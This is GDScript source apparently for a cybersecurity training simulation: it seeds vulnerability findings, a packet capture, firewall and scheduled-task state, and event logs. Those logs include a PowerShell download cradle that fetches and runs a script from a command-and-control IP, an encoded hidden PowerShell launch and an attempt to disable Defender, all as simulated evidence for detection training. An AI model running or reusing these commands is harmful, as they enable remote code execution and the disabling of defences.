		log_event("Firewall", 5157 if enabled else 5158, "Warning" if enabled and String(rule["action"]) == "Block" else "Information", machine_name, "Firewall rule " + String(rule["name"]) + " (" + String(rule["direction"]) + " " + String(rule["protocol"]) + "/" + str(rule["port"]) + ") was " + state_text + " for " + String(rule["remote"]) + ".", true)
		if String(rule["id"]) == "c2-out":
			if enabled:
				if not is_ip_blocked("185.220.101.45"):
					blocked_ips.append("185.220.101.45")
			else:
				blocked_ips.erase("185.220.101.45")
		return "Firewall rule " + String(rule["name"]) + " " + state_text + "."
	return "No firewall rule with that id."

# --- Scheduled tasks and persistence ------------------------------------
var scheduled_tasks: Array = []

func _build_schedule() -> void:
	if not scheduled_tasks.is_empty():
		return
	scheduled_tasks = [
		{"id": "defrag", "name": "Weekly disk defrag", "binary": "C:\\Windows\\System32\\defrag.exe", "schedule": "Weekly · Sunday 02:00", "user": "SYSTEM", "enabled": true, "malicious": false},
		{"id": "retention", "name": "Log retention sweep", "binary": "C:\\Windows\\System32\\wevtutil.exe", "schedule": "Daily · 03:30", "user": "SYSTEM", "enabled": true, "malicious": false},
		{"id": "telemetry", "name": "VantaTelemetry", "binary": "C:\\Users\\Public\\update-checker.exe", "schedule": "Every 5 minutes", "user": "SYSTEM", "enabled": true, "malicious": true},
	]

func scheduled_task_rows() -> Array:
	_build_schedule()
	return scheduled_tasks

func toggle_scheduled_task(id: String, enabled: bool) -> String:
	_build_schedule()
	for raw in scheduled_tasks:
		var task: Dictionary = raw
		if String(task["id"]) != id:
			continue
		task["enabled"] = enabled
		log_event("TaskScheduler", 4702 if enabled else 4699, "Warning" if bool(task["malicious"]) else "Information", machine_name, "Scheduled task " + String(task["name"]) + " (" + String(task["binary"]) + ") was " + ("enabled" if enabled else "disabled") + ".", bool(task["malicious"]) and enabled)
		if not enabled and String(task["id"]) == String(incident_plan().get("persistence_task", "")):
			_incident_step("persistence")
		return String(task["name"]) + (" enabled." if enabled else " disabled.")
	return "No scheduled task with that id."

func delete_scheduled_task(id: String) -> String:
	_build_schedule()
	for i in range(scheduled_tasks.size()):
		var task: Dictionary = scheduled_tasks[i]
		if String(task["id"]) != id:
			continue
		if bool(task["malicious"]):
			# A Run key recreates the task, so deletion alone is not remediation.
			push_notification("Persistence detected", "VantaTelemetry was recreated from HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run.", "Task Scheduler")
			return "The task was recreated minutes later: HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run still launches " + String(task["binary"]) + ". Disable the Run value first."
		scheduled_tasks.remove_at(i)
		log_event("TaskScheduler", 4699, "Information", machine_name, "Scheduled task " + String(task["name"]) + " was deleted.")
		return "Deleted " + String(task["name"]) + "."
	return "No scheduled task with that id."

func _build_cyber() -> void:
	_build_network()
	_build_domain()
	_build_company()
	if not vulnerabilities.is_empty():
		return
	# Findings and the captured traffic come from the pack when it has them.
	var scenario := EngagementCatalog.scenario(engagement_id)
	if scenario.has("vulnerabilities"):
		vulnerabilities = scenario["vulnerabilities"]
	if scenario.has("packets"):
		packet_capture = scenario["packets"]
	if vulnerabilities.is_empty():
		vulnerabilities = [
			_vuln("VANTA-001", "10.20.4.31", "Critical", "9.8", 8080, "Default Tomcat manager credentials",
				"The Tomcat manager listens on 8080 and accepts the default admin:changeme login. Anyone on the corporate LAN can deploy a WAR file and run code as the service account.",
				"admin:changeme in /opt/tomcat/conf/tomcat-users.xml (manager-gui role)",
				"Replace the default credentials, remove manager-gui from service accounts, and restrict /manager to the administrative network.",
				"Open"),
			_vuln("VANTA-002", "10.20.4.31", "High", "8.1", 22, "Service account password reused across SSH and MySQL",
				"The svc_backup account uses the same password for SSH on acme-app-01 and MySQL on acme-db-01, so one exposure unlocks both tiers.",
				"svc_backup / Winter-Sunrise-42 appears in the SSH and database configuration",
				"Rotate the service password, scope the account to a single service, and store the secret in a managed vault.",
				"Open"),
			_vuln("VANTA-003", "10.20.4.33", "Medium", "6.5", 3306, "MySQL exposed to the entire corporate LAN",
				"The database accepts connections from 10.20.4.0/24 rather than only the application tier, widening the reachable surface of the ACME data.",
				"10.20.4.33:3306 answers a connection from the analyst workstation",
				"Restrict the listener to the application host and require TLS for database connections.",
				"Open"),
			_vuln("VANTA-004", "10.20.4.44", "Medium", "5.3", 443, "Default certificate on the ACME certificate host",
				"acme-cert-01 serves the snakeoil default certificate, and the deployment note says the real certificate expires in 12 days.",
				"nginx default_server uses /etc/ssl/certs/ssl-cert-snakeoil.pem",
				"Install the ACME certificate, remove the default vhost, and add expiry monitoring.",
				"Open"),
			_vuln("VANTA-005", "10.20.4.12", "Low", "3.1", 445, "SMB signing is not required on the file server",
				"The file server accepts SMB sessions without requiring signing, which leaves relay attacks possible on the internal network.",
				"fs-01 SMB configuration reports signing as optional",
				"Require SMB signing through policy and monitor for unsigned sessions.",
				"Open"),
			_vuln("VANTA-006", "10.20.4.35", "High", "8.8", 8080, "Unauthenticated Jenkins script console",
				"The build server runs with security disabled, so anyone who can reach 8080 can open the script console and run commands as the jenkins service account. That account deploys to the application tier.",
				"config.xml on acme-ci-01 sets useSecurity=false and an Unsecured authorization strategy",
				"Enable authentication and matrix authorisation, remove anonymous script access, and scope the deploy account to the application host.",
				"Open"),
			_vuln("VANTA-007", "10.20.8.15", "High", "7.5", 21, "Anonymous FTP with write access",
				"The legacy FTP share accepts anonymous logins and allows uploads, giving the internet a drop box directly beside the ACME application tier.",
				"ftp 10.20.8.15 answers USER anonymous and permits STOR on the root share",
				"Retire the share or require authenticated FTPS, and restrict the DMZ listener to the migration host only.",
				"Open"),
			_vuln("VANTA-008", "10.20.4.36", "Medium", "5.9", 8090, "Outdated Confluence with public exploits",
				"The engineering wiki runs Confluence 7.19.6, which is outside vendor support and has published remote code execution advisories for older 7.x releases.",
				"Server response header and confluence.cfg.xml both report 7.19.6",
				"Upgrade to a supported Confluence release, restrict 8090 to the engineering VLAN, and review the plugin inventory.",
				"Open"),
		]
	if packet_capture.is_empty():
		packet_capture = [
			_packet(1, "0.000000", "10.20.4.17", "10.20.0.10", "DNS", 74, "Standard query 0x1a2b A acme.example", 51234, 53, "0x0100"),
			_packet(2, "0.014521", "10.20.0.10", "10.20.4.17", "DNS", 90, "Standard query response 0x1a2b A acme.example A 10.20.8.10", 53, 51234, "0x8180"),
			_packet(3, "0.118402", "10.20.4.17", "10.20.4.31", "TCP", 74, "50234 > 8080 [SYN] Seq=0 Win=64240 Len=0", 50234, 8080, "0x0002"),
			_packet(4, "0.132008", "10.20.4.31", "10.20.4.17", "TCP", 74, "8080 > 50234 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0", 8080, 50234, "0x0012"),
			_packet(5, "0.134017", "10.20.4.17", "10.20.4.31", "HTTP", 412, "GET /manager/html HTTP/1.1  Host: acme-app-01:8080", 50234, 8080, "0x0018"),
			_packet(6, "0.148920", "10.20.4.31", "10.20.4.17", "HTTP", 528, "HTTP/1.1 401 Unauthorized  (WWW-Authenticate: Basic realm=Tomcat Manager)", 8080, 50234, "0x0018"),
			_packet(7, "0.213445", "10.20.4.17", "10.20.4.31", "HTTP", 486, "GET /manager/html HTTP/1.1  Authorization: Basic YWRtaW46Y2hhbmdlbWU=", 50234, 8080, "0x0018"),
			_packet(8, "0.402115", "10.20.4.17", "10.20.4.44", "TLS", 517, "Client Hello (SNI: acme-cert-01.vanta.local)", 50988, 443, "0x0018"),
			_packet(9, "0.431882", "10.20.4.44", "10.20.4.17", "TLS", 1042, "Server Hello, Certificate (CN=acme-cert-01, default snakeoil)", 443, 50988, "0x0018"),
			_packet(10, "0.615209", "10.20.4.17", "10.20.4.12", "SMB2", 318, "Negotiate Protocol Request", 50322, 445, "0x0018"),
			_packet(11, "0.702844", "10.20.4.17", "10.20.4.10", "Kerberos", 289, "AS-REQ (a.johnson@VANTA.LOCAL)", 50110, 88, "0x0018"),
			_packet(12, "0.804512", "10.20.4.17", "10.20.4.33", "TCP", 74, "50344 > 3306 [SYN]", 50344, 3306, "0x0002"),
			_packet(13, "1.023665", "10.20.4.17", "10.20.8.20", "SMTP", 221, "EHLO WKS-ANALYST-07", 50222, 25, "0x0018"),
			_packet(14, "1.215004", "10.20.4.17", "10.20.4.21", "ICMP", 98, "Echo (ping) request  id=0x0012, seq=1/256, ttl=64", 0, 0, ""),
			_packet(15, "1.480332", "10.20.4.17", "185.220.101.45", "TLS", 583, "Client Hello (SNI: update-checker.example)", 50777, 443, "0x0018"),
			_packet(16, "1.602771", "10.20.4.17", "broadcast", "ARP", 42, "Who has 10.20.4.1? Tell 10.20.4.17", 0, 0, ""),
			_packet(17, "1.884002", "10.20.4.17", "10.20.4.35", "TCP", 74, "51880 > 8080 [SYN] Seq=0 Win=64240 Len=0", 51880, 8080, "0x0002"),
			_packet(18, "1.902114", "10.20.4.35", "10.20.4.17", "HTTP", 386, "HTTP/1.1 200 OK  X-Jenkins: 2.452  (no authentication)", 8080, 51880, "0x0018"),
			_packet(19, "2.104388", "10.20.4.17", "10.20.4.35", "HTTP", 442, "POST /scriptText HTTP/1.1  (Groovy script console)", 51880, 8080, "0x0018"),
			_packet(20, "2.330109", "10.20.4.17", "10.20.4.36", "HTTP", 378, "GET /login.action HTTP/1.1  Host: acme-wiki-01", 51990, 8090, "0x0018"),
			_packet(21, "2.550844", "10.20.4.36", "10.20.4.17", "HTTP", 612, "HTTP/1.1 200 OK  (Confluence 7.19.6)", 8090, 51990, "0x0018"),
			_packet(22, "2.914007", "10.20.4.17", "10.20.8.15", "FTP", 96, "Request: USER anonymous", 50411, 21, "0x0018"),
			_packet(23, "2.938112", "10.20.8.15", "10.20.4.17", "FTP", 108, "Response: 230 Login successful (anonymous)", 21, 50411, "0x0018"),
			_packet(24, "3.104557", "10.20.4.17", "10.20.4.12", "SMB2", 382, "Tree Connect Request \\\\fs-01\\Clients", 50512, 445, "0x0018"),
		]
	event_log = [
		_event("10:32:45", "Security", 4625, "Warning", "dc-01", "An account failed to log on. Subject: a.johnson, Source: 10.20.4.31, Logon type: 3."),
		_event("10:31:12", "EDR", 1116, "Warning", machine_name, "VANTA Endpoint Sensor detected a malicious file and moved it to quarantine."),
		_event("10:30:05", "Security", 4624, "Information", machine_name, "An account was successfully logged on. Logon type: 2."),
		_event("10:28:33", "Firewall", 5157, "Warning", "dmz-fw-01", "The Windows Filtering Platform has blocked a connection from 198.51.100.23 to 10.20.8.10:443."),
		_event("10:24:10", "EDR", 4104, "Critical", machine_name, "Outbound connection to a known command-and-control address 185.220.101.45 was blocked."),
		_event("10:18:02", "Firewall", 5156, "Information", "dmz-fw-01", "The Windows Filtering Platform has permitted a connection from 192.0.2.88 to 10.20.8.10:80."),
		_event("10:05:41", "Security", 4776, "Warning", "dc-01", "The computer attempted to validate the credentials for an account. Authentication package: NTLM."),
		_event("09:52:18", "Application", 1134, "Information", "acme-cert-01", "Certificate expiry monitor: the default certificate on port 443 expires in 12 days."),
		_event("09:44:03", "Firewall", 5157, "Warning", "dmz-fw-01", "Inbound port scan from 203.0.113.45 was blocked at the DMZ firewall."),
		_event("09:31:27", "Security", 4688, "Information", machine_name, "A new process has been created: powershell.exe -nop -w hidden -enc <base64>."),
		_event("09:31:29", "PowerShell", 4104, "Warning", machine_name, "Script block logging captured a download cradle: IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.45/a.ps1')."),
		_event("09:33:02", "PowerShell", 800, "Information", machine_name, "Pipeline execution details: Get-MpPreference | Set-MpPreference -DisableRealtimeMonitoring $true (attempt blocked by policy)."),
		_event("09:12:55", "Security", 4720, "Information", "dc-01", "A user account was created: svc_temp_admin, created by a.johnson."),
		_event("08:58:34", "Security", 4624, "Information", "vpn-gw-01", "An account was successfully logged on from 203.0.113.78 (VPN)."),
		_event("08:41:19", "Application", 404, "Information", "acme-web-01", "Repeated request to /admin/login returned 404 (18 attempts in 5 minutes)."),
		_event("Yesterday 22:17:44", "EDR", 4104, "Critical", machine_name, "Blocked outbound connection to 185.220.101.45:443 (Luminous Mantle indicator)."),
		_event("Yesterday 21:36:08", "Security", 4624, "Information", machine_name, "Sign-in from a new device: Chrome on Windows, 203.0.113.78."),
		_event("Yesterday 19:02:51", "Security", 4672, "Warning", "dc-01", "Special privileges assigned to a new logon: SeDebugPrivilege, SeTcbPrivilege."),
		_event("Yesterday 16:48:02", "Firewall", 5156, "Information", "dmz-fw-01", "Permitted an outbound transfer of 412 MB from 10.20.4.12 to 203.0.113.200:443."),
		_event("Yesterday 14:12:37", "EDR", 1116, "Critical", machine_name, "Malware quarantined: invoice_88213.pdf.exe."),
		_event("Yesterday 11:27:09", "Firewall", 5157, "Warning", "dmz-fw-01", "Reconnaissance scan from 192.0.2.88 blocked at the DMZ firewall."),
		_event("07:05:00", "System", 7045, "Information", machine_name, "A service was installed: VANTA Endpoint Sensor 4.2."),
		_event("07:01:12", "Security", 1102, "Warning", machine_name, "The audit log was cleared. Subject: WKS-ANALYST-07\\a.johnson."),
		_event("10:36:44", "Application", 2003, "Information", "acme-ci-01", "Jenkins controller started with security disabled. Script approval is bypassed for the jenkins account."),
		_event("10:35:51", "Security", 4624, "Information", "acme-ci-01", "An account was successfully logged on. Logon type: 3. Source: 10.20.4.17. Account: jenkins."),
		_event("10:34:06", "Application", 4000, "Warning", "acme-wiki-01", "Confluence version check: 7.19.6 is outside the supported branch. Plugin inventory reports 14 outdated add-ons."),
		_event("10:33:22", "Security", 4663, "Information", "acme-ftp-01", "An attempt was made to access an object. Object: C:\\inetpub\\ftproot. Account: ANONYMOUS LOGON."),
		_event("10:32:07", "System", 7036, "Information", "acme-ftp-01", "The FTP Server service entered the running state after the migration rollback."),
		_event("09:48:10", "Application", 1001, "Information", "acme-cert-01", "Certificate renewal workflow started for CN=acme.example. Expected completion 2026-12-11."),
	]

func _vuln(id: String, host: String, severity: String, cvss: String, port: int, title: String, description: String, evidence: String, remediation: String, status: String) -> Dictionary:
	var h := host_by_ip(host)
	return {
		"id": id,
		"host": host,
		"hostname": String(h.get("hostname", host)),
		"severity": severity,
		"cvss": cvss,
		"port": port,
		"title": title,
		"description": description,
		"evidence": evidence,
		"remediation": remediation,
		"status": status,
	}

func _packet(no: int, time: String, src: String, dst: String, protocol: String, length: int, info: String, src_port: int, dst_port: int, flags: String) -> Dictionary:
	return {
		"no": no,
		"time": time,
		"src": src,
		"dst": dst,
		"protocol": protocol,
		"length": length,
		"info": info,
		"src_port": src_port,
		"dst_port": dst_port,
		"flags": flags,
		"src_mac": _mac(src),
		"dst_mac": _mac(dst),
		"ttl": 64,
	}

func _mac(ip: String) -> String:
	if ip == "broadcast":
		return "ff:ff:ff:ff:ff:ff"
	var parts := ip.split(".")
	if parts.size() != 4:
		return "ff:ff:ff:ff:ff:ff"
	return "02:00:%02x:%02x:%02x:%02x" % [int(parts[0]), int(parts[1]), int(parts[2]), int(parts[3])]

func _event(time: String, source: String, event_id: int, level: String, computer: String, message: String) -> Dictionary:
	return {"time": time, "source": source, "event_id": event_id, "level": level, "computer": computer, "message": message}

func vuln_counts() -> Dictionary:
	var out := {"total": 0, "critical": 0, "high": 0, "medium": 0, "low": 0}
	for v in vulnerabilities:
		out["total"] = int(out["total"]) + 1
		var key := String(v["severity"]).to_lower()
		if out.has(key):
			out[key] = int(out[key]) + 1
	return out

func packets_matching(filter: String) -> Array:
	var needle := filter.strip_edges().to_lower()
	if needle == "":
		return packet_capture
	var out: Array = []
	for p in packet_capture:
		var hay := ("%s %s %s %s %s %s" % [p["src"], p["dst"], p["protocol"], p["info"], p["src_port"], p["dst_port"]]).to_lower()
		if _query_matches(hay, needle):
			out.append(p)
	if not out.is_empty() and _case_indicator(needle):
		note_case_step("packet")
	return out

func event_counts() -> Dictionary:
	var out := {"total": 0, "warning": 0, "error": 0, "critical": 0}
	for e in event_log:
		out["total"] = int(out["total"]) + 1
		var level := String(e["level"])
		if level == "Warning":
			out["warning"] = int(out["warning"]) + 1
		elif level == "Error":
			out["error"] = int(out["error"]) + 1
		elif level == "Critical":
			out["critical"] = int(out["critical"]) + 1
	return out

func filtered_events(source: String, search: String, level: String = "All") -> Array:
	var needle := search.strip_edges().to_lower()
	var out: Array = []
	for e in event_log:
		if source != "All" and String(e["source"]) != source:
			continue
		if level != "All" and String(e["level"]) != level:
			continue
		var hay := ("%s %s %s %s %s" % [e["message"], e["computer"], e["event_id"], e["level"], e["source"]]).to_lower()
		if needle != "" and not _query_matches(hay, needle):
			continue
		out.append(e)
	if not out.is_empty() and _case_indicator(needle):
		note_case_step("log")
	return out

func _query_matches(hay: String, query: String) -> bool:
	var any := false
	for token in query.split(" ", false):
		var t := String(token)
		if t == "==" or t == "&&" or t == "and" or t == "||":
			continue
		any = true
		if not hay.contains(t):
			return false
	return any

func _build_apps() -> void:
	apps = [
		{"id": "explorer", "name": "File Explorer", "icon": "folder", "tint": Color("#ffc65c"), "size": Vector2i(980, 640)},
		{"id": "terminal", "name": "Terminal", "icon": "terminal", "tint": Color("#cbd1dc"), "size": Vector2i(880, 560)},
		{"id": "taskmgr", "name": "Task Manager", "icon": "monitor", "tint": Color("#7fd4a8"), "size": Vector2i(900, 600)},
		{"id": "compmgmt", "name": "Computer Management", "icon": "windows", "tint": Color("#8b9dff"), "size": Vector2i(1120, 740)},
		{"id": "rdp", "name": "Remote Desktop", "icon": "monitor", "tint": Color("#7fd4a8"), "size": Vector2i(1100, 720)},
		{"id": "mail", "name": "Mail", "icon": "mail", "tint": Color("#8ab4ff"), "size": Vector2i(1000, 640)},
		{"id": "portal", "name": "Company Portal", "icon": "portal", "tint": Color("#b197fc"), "size": Vector2i(1020, 680)},
		{"id": "taskboard", "name": "Task Board", "icon": "grid", "tint": Color("#4ec9b0"), "size": Vector2i(1000, 660)},
		{"id": "chat", "name": "Team Chat", "icon": "chat", "tint": Color("#ff9ad5"), "size": Vector2i(920, 620)},
		{"id": "netscan", "name": "Network Scanner", "icon": "wifi", "tint": Color("#4cc9f0"), "size": Vector2i(1020, 680)},
		{"id": "packets", "name": "Packet Analyzer", "icon": "activity", "tint": Color("#7fd4a8"), "size": Vector2i(1040, 700)},
		{"id": "vulnscan", "name": "Vulnerability Scanner", "icon": "bug", "tint": Color("#ff9f6e"), "size": Vector2i(1020, 680)},
		{"id": "logs", "name": "Log Analyzer", "icon": "notes", "tint": Color("#cbd1dc"), "size": Vector2i(1020, 680)},
		{"id": "hashes", "name": "Hash Calculator", "icon": "hash", "tint": Color("#b197fc"), "size": Vector2i(820, 620)},
		{"id": "report", "name": "Assessment Report", "icon": "report", "tint": Color("#5cd79a"), "size": Vector2i(1020, 700)},
		{"id": "career", "name": "Career", "icon": "user", "tint": Color("#ffd98a"), "size": Vector2i(1060, 720)},
		{"id": "browser", "name": "Browser", "icon": "browser", "tint": Color("#62c8ff"), "size": Vector2i(1120, 720)},
		{"id": "soc", "name": "SOC Sentinel", "icon": "shield", "tint": Color("#8b9dff"), "size": Vector2i(1180, 760)},
		{"id": "casefile", "name": "Case File", "icon": "shield", "tint": Color("#8b9dff"), "size": Vector2i(1140, 720)},
		{"id": "cloud", "name": "Cloud Console", "icon": "browser", "tint": Color("#62c8ff"), "size": Vector2i(1060, 700)},
		{"id": "notes", "name": "Notes", "icon": "notes", "tint": Color("#ffd98a"), "size": Vector2i(940, 640)},
		{"id": "calc", "name": "Calculator", "icon": "calc", "tint": Color("#aeb5c6"), "size": Vector2i(372, 600), "min": Vector2i(340, 480)},
		{"id": "photos", "name": "Photos", "icon": "image", "tint": Color("#ff9ad5"), "size": Vector2i(1020, 680)},
		{"id": "archive", "name": "Archive Manager", "icon": "archive", "tint": Color("#c8b48a"), "size": Vector2i(1000, 640)},
		{"id": "settings", "name": "Settings", "icon": "gear", "tint": Color("#b2b9c8"), "size": Vector2i(920, 660)},
		{"id": "pdf", "name": "PDF Reader", "icon": "file", "tint": Color("#ff9f6e"), "size": Vector2i(940, 720)},
	]
	if is_learning():
		# The guide is part of the machine in Learning Mode, not an overlay that
		# knows more than the simulation does.
		apps.append({"id": "learning", "name": "Learning Guide", "icon": "grid", "tint": Color("#5cd79a"), "size": Vector2i(1120, 760)})
	placeholder_apps = [
		{"id": "calendar", "name": "Calendar", "icon": "calendar", "tint": Color("#8ab4ff")},
		{"id": "screenshot", "name": "Screenshot Utility", "icon": "image", "tint": Color("#7fd4a8")},
	]

func _build_notes() -> void:
	notes = []
	note_seq = 1
	notes.append(_note("n1", "Shift handover", "- SOC queue is quiet; two low alerts still open\n- Evidence lives in " + client_folder() + "/evidence\n- Hash everything before attaching it to the report\n- Handover note for the next analyst goes here\n", "09:02"))
	trim_notes()

func _note(id: String, title: String, body: String, updated: String = "") -> Dictionary:
	return {"id": id, "title": title, "body": body, "updated": updated if updated != "" else _stamp()}

func _stamp() -> String:
	return sim_clock_text()

func trim_notes() -> void:
	notes.sort_custom(func(a, b): return String(a["updated"]) > String(b["updated"]))

func note_by_id(id: String) -> Dictionary:
	for n in notes:
		if String(n["id"]) == id:
			return n
	return {}

func new_note() -> String:
	note_seq += 1
	var id := "n" + str(note_seq)
	notes.append(_note(id, "Untitled note", ""))
	trim_notes()
	return id

func update_note(id: String, title: String, body: String) -> void:
	for n in notes:
		if String(n["id"]) == id:
			n["title"] = title.strip_edges() if title.strip_edges() != "" else "Untitled note"
			n["body"] = body
			n["updated"] = _stamp()
			trim_notes()
			return

func delete_note(id: String) -> bool:
	for i in range(notes.size()):
		if String(notes[i]["id"]) == id:
			notes.remove_at(i)
			return true
	return false

const PHOTO_META := {
	"site_visit_01.png": {"taken": "2026-12-08 10:42", "camera": "Pixel 8 Pro", "location": "ACME HQ lobby", "caption": "Badge reader at the main entrance"},
	"whiteboard_plan.png": {"taken": "2026-12-08 11:15", "camera": "Pixel 8 Pro", "location": "ACME war room", "caption": "Scope board from the kickoff meeting"},
	"deck_front.jpg": {"taken": "2026-12-08 09:31", "camera": "Pixel 8 Pro", "location": "Visitor parking", "caption": "Building front desk, logged for the report"},
	"rack_view.jpg": {"taken": "2026-12-08 13:04", "camera": "Pixel 8 Pro", "location": "ACME server room", "caption": "Top-of-rack switch and patch panel"},
	"cert_expiry.png": {"taken": "2026-12-09 15:22", "camera": "Desktop capture", "location": "WKS-ANALYST-07", "caption": "Certificate details for acme-cert-01"},
}

func photos() -> Array:
	var out: Array = []
	for node in children_of("/Pictures"):
		if node["type"] != "file":
			continue
		var name := String(node["name"])
		var meta: Dictionary = PHOTO_META.get(name, {})
		out.append({
			"path": String(node["path"]),
			"name": name,
			"taken": String(meta.get("taken", "Unknown")),
			"camera": String(meta.get("camera", "Unknown")),
			"location": String(meta.get("location", "")),
			"caption": String(meta.get("caption", "")),
			"bytes": String(node.get("content", "")).length(),
			"favorite": photo_favorites.has(String(node["path"])),
		})
	out.sort_custom(func(a, b): return String(a["taken"]) > String(b["taken"]))
	return out

func set_photo_favorite(path: String, favorite: bool) -> void:
	if favorite:
		photo_favorites[path] = true
	else:
		photo_favorites.erase(path)

func all_files(path: String = "/") -> Array:
	var out: Array = []
	var node := resolve(path)
	if node.is_empty():
		return out
	if node["type"] == "file":
		out.append(node)
		return out
	for child in children_of(path):
		for file in all_files(String(child["path"])):
			out.append(file)
	return out

func all_folders(path: String = "/") -> Array:
	var out: Array = []
	var node := resolve(path)
	if node.is_empty() or node["type"] != "folder":
		return out
	out.append(path)
	for child in children_of(path):
		if child["type"] == "folder":
			for sub in all_folders(String(child["path"])):
				out.append(sub)
	return out

const ARCHIVE_DIR := "user://archives"

func archive_paths() -> Array:
	var out: Array = []
	if not DirAccess.dir_exists_absolute(ARCHIVE_DIR):
		return out
	for file in DirAccess.get_files_at(ARCHIVE_DIR):
		if file.get_extension().to_lower() != "zip":
			continue
		out.append(file)
	out.sort()
	return out

func archive_size(file: String) -> int:
	var path := ARCHIVE_DIR.path_join(file)
	return int(FileAccess.get_file_as_bytes(path).size()) if FileAccess.file_exists(path) else 0

func archive_files_in(folder: String, base: String = "") -> Array:
	var out: Array = []
	var node := resolve(folder)
	if node.is_empty() or node["type"] != "folder":
		return out
	for child in children_of(folder):
		var name := String(child["name"])
		var rel := name if base == "" else base + "/" + name
		if child["type"] == "file":
			out.append({"rel": rel, "content": String(child.get("content", ""))})
		else:
			for sub in archive_files_in(String(child["path"]), rel):
				out.append(sub)
	return out

func create_archive(name: String, folder: String) -> String:
	var clean := name.strip_edges().validate_filename()
	if clean.to_lower().ends_with(".zip"):
		clean = clean.substr(0, clean.length() - 4)
	if clean == "":
		return "An archive needs a name."
	if resolve(folder).is_empty():
		return "That folder can't be packed."
	var files := archive_files_in(folder)
	if files.is_empty():
		return "That folder is empty; there is nothing to pack."
	DirAccess.make_dir_recursive_absolute(ARCHIVE_DIR)
	var file_name := clean + ".zip"
	var suffix := 1
	while FileAccess.file_exists(ARCHIVE_DIR.path_join(file_name)):
		suffix += 1
		file_name = clean + "-" + str(suffix) + ".zip"
	var pack := ZIPPacker.new()
	if pack.open(ARCHIVE_DIR.path_join(file_name)) != OK:
		return "The archive could not be written."
	for item in files:
		pack.start_file(String(item["rel"]))
		pack.write_file(String(item["content"]).to_utf8_buffer())
		pack.close_file()
	pack.close()
	return "Created " + file_name + " with " + str(files.size()) + " file" + ("" if files.size() == 1 else "s") + "."

func create_archive_of(path: String, name: String = "") -> String:
	var node := resolve(path)
	if node.is_empty():
		return "That item can't be packed."
	if node["type"] == "folder":
		return create_archive(name if name != "" else String(node["name"]), path)
	var clean := (name if name != "" else String(node["name"]).get_basename()).strip_edges().validate_filename()
	if clean.to_lower().ends_with(".zip"):
		clean = clean.substr(0, clean.length() - 4)
	if clean == "":
		return "An archive needs a name."
	DirAccess.make_dir_recursive_absolute(ARCHIVE_DIR)
	var file_name := clean + ".zip"
	var suffix := 1
	while FileAccess.file_exists(ARCHIVE_DIR.path_join(file_name)):
		suffix += 1
		file_name = clean + "-" + str(suffix) + ".zip"
	var pack := ZIPPacker.new()
	if pack.open(ARCHIVE_DIR.path_join(file_name)) != OK:
		return "The archive could not be written."
	pack.start_file(String(node["name"]))
	pack.write_file(String(node.get("content", "")).to_utf8_buffer())
	pack.close_file()
	pack.close()
	return "Created " + file_name + " with 1 file."

func archive_entries(file: String) -> Array:
	var out: Array = []
	var path := ARCHIVE_DIR.path_join(file)
	if not FileAccess.file_exists(path):
		return out
	var reader := ZIPReader.new()
	if reader.open(path) != OK:
		return out
	for entry in reader.get_files():
		var is_dir: bool = entry.ends_with("/")
		var size := 0 if is_dir else int(reader.read_file(entry).size())
		out.append({"name": entry, "dir": is_dir, "bytes": size})
	reader.close()
	return out

func extract_archive(file: String, target: String) -> String:
	var path := ARCHIVE_DIR.path_join(file)
	if not FileAccess.file_exists(path):
		return "That archive is gone."
	if resolve(target).is_empty() or resolve(target)["type"] != "folder":
		return "That extraction folder doesn't exist."
	var reader := ZIPReader.new()
	if reader.open(path) != OK:
		return "The archive could not be read."
	var count := 0
	for entry in reader.get_files():
		var rel := entry.trim_prefix("/")
		if rel == "":
			continue
		var is_dir: bool = entry.ends_with("/")
		var parts := rel.trim_suffix("/").split("/", false)
		var here := target
		for i in range(parts.size() - 1):
			here = here.path_join(String(parts[i]))
			if resolve(here).is_empty():
				make_folder(here.rsplit("/", true)[0], String(parts[i]))
		if is_dir:
			if resolve(here.path_join(String(parts[parts.size() - 1]))).is_empty():
				make_folder(here, String(parts[parts.size() - 1]))
			continue
		var bytes := reader.read_file(entry)
		write_file(here.path_join(String(parts[parts.size() - 1])), bytes.get_string_from_utf8())
		count += 1
	reader.close()
	return "Extracted " + str(count) + " file" + ("" if count == 1 else "s") + " into " + target + "."

func delete_archive(file: String) -> bool:
	var path := ARCHIVE_DIR.path_join(file)
	if not FileAccess.file_exists(path):
		return false
	return DirAccess.remove_absolute(path) == OK

func _build_filesystem() -> void:
	_root = {"name": "This PC", "type": "folder", "path": "/", "children": {}, "content": ""}
	_add_folder(_root, "Desktop")
	_add_folder(_root, "Documents")
	_add_folder(_root, "Downloads")
	_add_folder(_root, "Pictures")
	_add_folder(_root, "Music")
	_add_folder(_root, "Videos")
	_add_folder(_root, "Recycle Bin")
	# The file server's shares live in the same disk, so a share is a path with
	# two permissions on it, not a second machine with its own tree.
	var shares_root := _add_folder(_root, "Shares")
	var finance_share := _add_folder(shares_root, "Finance")
	_add_file(finance_share, "close_checklist.md", """# Month-end close checklist

- [x] Bank reconciliation
- [ ] Accruals posted
- [ ] Payroll approved by the controller
- [ ] Forecast signed off
""")
	_add_file(finance_share, "payroll_2026.csv", """employee,department,gross,net
r.okada,Finance,6400,4820
a.mensah,Finance,5200,3980
""")
	var public_share := _add_folder(shares_root, "Public")
	_add_file(public_share, "it_handbook.md", """# IT handbook

Shared drives are mapped with net use. A share has its own permission, and the
folder ACL underneath it decides what happens inside.
""")
	var docs := resolve("/Documents")
	var clients := _add_folder(docs, "Clients")
	_seed_pack_files(clients)
	_add_file(resolve("/Desktop"), "assessment_checklist.md", """# Engagement checklist

- [x] Review authorized scope
- [x] Collect public information
- [ ] Network discovery
- [ ] Service analysis
- [ ] Vulnerability review
- [ ] Collect evidence
- [ ] Write the report
""")
	_add_file(resolve("/Downloads"), "suspicious_activity.log", """2026-12-07T10:28:33Z  auth    brute force attempt from 203.0.113.45
2026-12-07T10:31:12Z  web     malformed request to /admin/login
2026-12-07T10:39:05Z  dns     query to known phishing domain
2026-12-07T10:44:17Z  edr     unsigned binary blocked on WKS-ANALYST-07
""")
	var pictures := resolve("/Pictures")
	_add_file(pictures, "site_visit_01.png", "Photo 2026-12-08 10:42 - ACME HQ lobby - badge reader at the main entrance")
	_add_file(pictures, "whiteboard_plan.png", "Photo 2026-12-08 11:15 - ACME war room - scope board from the kickoff meeting")
